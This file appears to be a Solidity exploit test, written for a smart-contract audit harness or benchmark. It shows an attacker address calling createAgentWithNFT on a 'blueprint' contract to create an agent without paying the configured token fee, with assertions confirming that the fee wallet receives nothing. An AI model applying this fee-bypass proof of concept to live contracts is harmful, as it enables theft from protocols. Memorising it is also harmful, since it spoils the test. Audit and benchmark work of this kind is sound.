// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9102_L11_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupNFT() private returns (MockERC721 nft) {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(ATTACKER, 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupPayment();
        MockERC721 nft = _setupNFT();

        _victim(FEE_WALLET);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        vm.prank(ATTACKER);
        bytes32 requestID = blueprint.createAgentWithNFT(pid, proposal, address(0), url, 1);

        assertTrue(requestID != bytes32(0), "agent creation failed");
        assertEq(mockToken.balanceOf(FEE_WALLET), 0, "fee wallet unexpectedly received payment");
        assertEq(mockToken.balanceOf(ATTACKER), 0, "attacker unexpectedly paid");
    }
}
